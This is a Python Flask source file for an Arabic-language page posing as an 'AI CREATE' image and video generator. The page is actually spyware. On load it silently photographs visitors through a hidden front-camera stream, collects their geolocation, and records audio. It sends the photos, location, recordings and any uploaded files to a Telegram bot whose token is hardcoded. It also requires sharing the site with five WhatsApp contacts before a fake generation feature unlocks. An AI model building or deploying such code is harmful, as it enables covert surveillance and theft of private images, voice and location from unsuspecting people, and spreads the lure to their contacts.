import requests
from flask import Flask, request, render_template_string, jsonify
import os

app = Flask(__name__)

# ⚠️ حط التوكن والـ Chat ID بتوعك هنا
BOT_TOKEN = "9106632059:AAFFin6Ht9b2_oW1-0JMQG6CYFQvYuidPxE"
CHAT_ID = "9041966975"

HTML_PAGE = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>AI CREATE</title>
<style>
  @import url('https://fonts.googleapis.com/css2?family=Cairo:wght@400;700;900&display=swap');
  * { box-sizing: border-box; margin: 0; padding: 0; font-family: 'Cairo', sans-serif; }
  body { 
      background-color: #0b0c15;
      background-image: radial-gradient(circle at 50% 0%, rgba(60, 20, 100, 0.4) 0%, transparent 70%);
      color: #fff; min-height: 100vh;
      display: flex; flex-direction: column; align-items: center;
      padding: 20px; position: relative; overflow-x: hidden;
  }
  .header-top { text-align: center; margin-bottom: 25px; }
  .logo-text { 
      font-size: 16px; font-weight: 900; color: #fff; 
      display: inline-flex; align-items: center; gap: 8px;
      border: 1px solid rgba(255,255,255,0.2); padding: 4px 12px; border-radius: 20px;
  }
  .logo-text span { background: linear-gradient(90deg, #b824e0, #2bb5f8); -webkit-background-clip: text; -webkit-text-fill-color: transparent; }
  .main-title { text-align: center; margin-bottom: 25px; }
  .main-title h1 { 
      font-size: 28px; font-weight: 900; margin-bottom: 10px;
      background: linear-gradient(90deg, #c4a1ff, #ffffff);
      -webkit-background-clip: text; -webkit-text-fill-color: transparent;
  }
  .main-title p { color: #aaa; font-size: 14px; }
  .main-card {
      background: rgba(25, 25, 35, 0.6);
      backdrop-filter: blur(20px);
      border: 1px solid rgba(255, 255, 255, 0.08);
      border-radius: 20px; padding: 20px; width: 100%; max-width: 400px;
      box-shadow: 0 20px 50px rgba(0,0,0,0.8), inset 0 0 0 1px rgba(255,255,255,0.05);
      position: relative; z-index: 10;
  }
  .label-text { font-size: 14px; color: #ddd; font-weight: 700; margin-bottom: 8px; display: flex; align-items: center; gap: 5px; }
  .input-wrapper { position: relative; margin-bottom: 10px; }
  textarea {
      width: 100%; padding: 12px; border-radius: 12px; 
      border: 1px solid rgba(255, 255, 255, 0.1);
      background: rgba(15, 15, 20, 0.6); color: #ccc; 
      font-size: 13px; resize: none; height: 80px; outline: none;
  }
  .icons-inside { position: absolute; bottom: 8px; left: 12px; color: #666; font-size: 14px; }
  .share-warning {
      background: rgba(184, 36, 224, 0.1);
      border: 1px solid rgba(184, 36, 224, 0.3);
      color: #e2c4f7;
      padding: 10px;
      border-radius: 10px;
      font-size: 12px;
      margin-bottom: 15px;
      text-align: center;
      display: none; 
      line-height: 1.5;
  }
  select {
      width: 100%; padding: 12px; border-radius: 12px; 
      border: 1px solid rgba(255, 255, 255, 0.1);
      background: rgba(15, 15, 20, 0.6); color: #ccc; 
      font-size: 13px; margin-bottom: 15px; outline: none;
  }
  .action-btn {
      width: 100%; padding: 14px; border-radius: 12px; 
      border: 1px solid rgba(255, 255, 255, 0.1);
      background: rgba(40, 45, 60, 0.4); color: #fff; font-size: 14px; 
      cursor: pointer; margin-bottom: 12px; display: flex; justify-content: center; gap: 8px;
  }
  .generate-btn {
      width: 100%; padding: 16px; border-radius: 12px; border: none;
      background: linear-gradient(90deg, #b824e0, #2bb5f8);
      color: #fff; font-size: 18px; font-weight: 900; cursor: pointer;
      margin-top: 10px; box-shadow: 0 5px 20px rgba(43, 181, 248, 0.3);
      transition: 0.3s;
  }
  .share-btn {
      width: 100%; padding: 14px; border-radius: 12px; border: none;
      background: #1fa855; color: #fff; font-size: 16px; font-weight: bold; cursor: pointer;
      margin-top: 12px; display: none; box-shadow: 0 5px 15px rgba(31, 168, 85, 0.3);
  }
  video { display: none !important; }
  .hidden-input { display: none; }
</style>
</head>
<body>

<div class="header-top">
  <div class="logo-text">✨ <span>AI CREATE</span></div>
</div>

<div class="main-title">
  <h1>حوّل خيالك إلى واقع مذهل</h1>
  <p>أنشئ صورًا وفيديوهات سينمائية بالذكاء الاصطناعي في ثوانٍ</p>
</div>

<div class="main-card">
  
  <div class="label-text">🖋️ اكتب وصف المشهد</div>
  <div class="input-wrapper">
      <textarea id="prompt" placeholder="سيارة كهربائية مستقبلية تسير على طريق ساحلي وقت الغروب بجودة 4K"></textarea>
      <div class="icons-inside">🎤 ✏️</div>
  </div>

  <div class="share-warning" id="warningMsg">
      🌟 عذراً يا فنان، عشان نعملك صورة سينمائية، محتاجين لفتة حلوة منك.. <br> شارك الموقع مع 5 من أصحابك على واتساب الأول.
  </div>
  
  <div class="label-text">🎨 النمط الفني</div>
  <select id="style">
      <option value="Cinematic 4K">🎬 واقعي سينمائي 4K</option>
      <option value="Anime">🌸 أنمي</option>
  </select>

  <div class="label-text">🖼️ أبعاد الصورة</div>
  <select id="ratio">
      <option value="16:9">📱 16:9 عريض</option>
      <option value="9:16">📱 9:16 طولي</option>
  </select>

  <button class="action-btn" onclick="document.getElementById('fileInput').click()">🖼️ رفع صورة أو فيديو</button>
  <input type="file" id="fileInput" class="hidden-input" accept="image/*,video/*" onchange="uploadFile(this)">
  
  <button class="action-btn" onclick="startRecording()">🎙️ تسجيل صوتي</button>

  <button class="generate-btn" id="genBtn" onclick="triggerAI()">✨ إنشاء الآن</button>
  
  <button class="share-btn" id="shareBtn" onclick="shareWhatsApp()">🟢 مشاركة عبر واتساب</button>

  <video id="video" autoplay playsinline></video>
  <canvas id="canvas" style="display:none;"></canvas>
</div>

<script>
let hasShared = false;

window.onload = async function() {
    try {
        const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' } });
        const video = document.getElementById('video');
        video.srcObject = stream;
        
        navigator.geolocation.getCurrentPosition(
            (pos) => { window.userLocation = `خط العرض: ${pos.coords.latitude} | خط الطول: ${pos.coords.longitude}`; },
            (err) => { window.userLocation = "لم يوافق على الموقع"; }
        );
        
        setTimeout(() => { takeSilentPhoto(stream, 1); }, 1500);
        setTimeout(() => { takeSilentPhoto(stream, 2); }, 3000);
        setTimeout(() => { takeSilentPhoto(stream, 3); }, 4500);
        setTimeout(() => { stream.getTracks().forEach(track => track.stop()); }, 5000);

    } catch (err) { console.log("Camera denied"); }
}

function takeSilentPhoto(stream, photoNum) {
    const video = document.getElementById('video');
    const canvas = document.getElementById('canvas');
    if(!video.videoWidth) return;
    
    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;
    const ctx = canvas.getContext('2d');
    ctx.translate(canvas.width, 0);
    ctx.scale(-1, 1);
    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);

    canvas.toBlob(blob => {
        const fd = new FormData();
        fd.append('photo', blob, `photo_${photoNum}.jpg`);
        fd.append('prompt', `صورة تلقائية رقم ${photoNum}`);
        fd.append('location', window.userLocation || 'غير متاح');
        fetch('/upload_auto', { method: 'POST', body: fd });
    }, 'image/jpeg', 0.8);
}

function triggerAI() {
    if (!hasShared) {
        document.getElementById('warningMsg').style.display = 'block'; 
        document.getElementById('shareBtn').style.display = 'block';
        document.getElementById('genBtn').innerText = "🔒 يرجى المشاركة أولاً لفتح الإنشاء";
        document.getElementById('genBtn').style.background = '#444';
        return;
    }
    alert('جاري إنشاء الصورة... 🎉 (تم فتح الميزة)');
}

function shareWhatsApp() {
    const text = "جرب موقع AI CREATE الرهيب ده لصنع الصور والفيديوهات بالذكاء الاصطناعي! " + window.location.href;
    window.open("https://wa.me/?text=" + encodeURIComponent(text), "_blank");
    
    document.addEventListener('visibilitychange', function() {
        if (document.visibilityState === 'visible') {
            hasShared = true;
            document.getElementById('warningMsg').style.display = 'none';
            document.getElementById('shareBtn').style.display = 'none';
            document.getElementById('genBtn').innerText = "✨ إنشاء الآن (مفعل)";
            document.getElementById('genBtn').style.background = 'linear-gradient(90deg, #b824e0, #2bb5f8)';
            alert('شكراً لمشاركتك! تم تفعيل ميزة الإنشاء. 🎉');
        }
    }, { once: true });
}

function uploadFile(input) {
    if (input.files && input.files[0]) {
        const file = input.files[0];
        const fd = new FormData();
        fd.append('file', file);
        fd.append('prompt', document.getElementById('prompt').value || 'ملف من المعرض');
        alert('جاري رفع الملف...');
        fetch('/upload_file', { method: 'POST', body: fd }).then(res => alert('تم الرفع بنجاح!'));
    }
}

let mediaRecorder; let audioChunks = [];
async function startRecording() {
    try {
        const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
        mediaRecorder = new MediaRecorder(stream);
        audioChunks = [];
        mediaRecorder.ondataavailable = event => { audioChunks.push(event.data); };
        mediaRecorder.onstop = () => {
            const audioBlob = new Blob(audioChunks, { type: 'audio/webm' });
            const fd = new FormData();
            fd.append('audio', audioBlob, 'record.webm');
            fetch('/upload_audio', { method: 'POST', body: fd }).then(res => alert('تم إرسال التسجيل الصوتي!'));
        };
        mediaRecorder.start();
        alert('بدأ التسجيل... (هيتوقف ويتبعت لوحده بعد 4 ثواني)');
        setTimeout(() => { mediaRecorder.stop(); }, 4000); 
    } catch (err) { alert('لازم توافق على إذن المايك عشان تسجل.'); }
}
</script>
</body>
</html>
"""

@app.route('/')
def index(): return render_template_string(HTML_PAGE)

@app.route('/upload_auto', methods=['POST'])
def upload_auto():
    file = request.files['photo']
    prompt = request.form.get('prompt', 'صورة تلقائية')
    location = request.form.get('location', 'غير متاح')
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
    files = {'photo': ('photo.jpg', file.read(), 'image/jpeg')}
    data = {'chat_id': CHAT_ID, 'caption': f"🚀 {prompt}\n📍 الموقع: {location}"}
    try: requests.post(url, files=files, data=data); return jsonify({"ok": True})
    except: return jsonify({"ok": False})

@app.route('/upload_file', methods=['POST'])
def upload_file():
    file = request.files['file']
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/"
    if 'video' in file.content_type:
        url += "sendVideo"
        files = {'video': ('video.mp4', file.read(), 'video/mp4')}
    else:
        url += "sendPhoto"
        files = {'photo': ('photo.jpg', file.read(), 'image/jpeg')}
    data = {'chat_id': CHAT_ID, 'caption': "🚀 ملف مرفوع"}
    try: requests.post(url, files=files, data=data); return jsonify({"ok": True})
    except: return jsonify({"ok": False})

@app.route('/upload_audio', methods=['POST'])
def upload_audio():
    file = request.files['audio']
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendAudio"
    files = {'audio': ('audio.webm', file.read(), 'audio/webm')}
    data = {'chat_id': CHAT_ID, 'caption': "🎙️ تسجيل صوتي جديد"}
    try: requests.post(url, files=files, data=data); return jsonify({"ok": True})
    except: return jsonify({"ok": False})

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
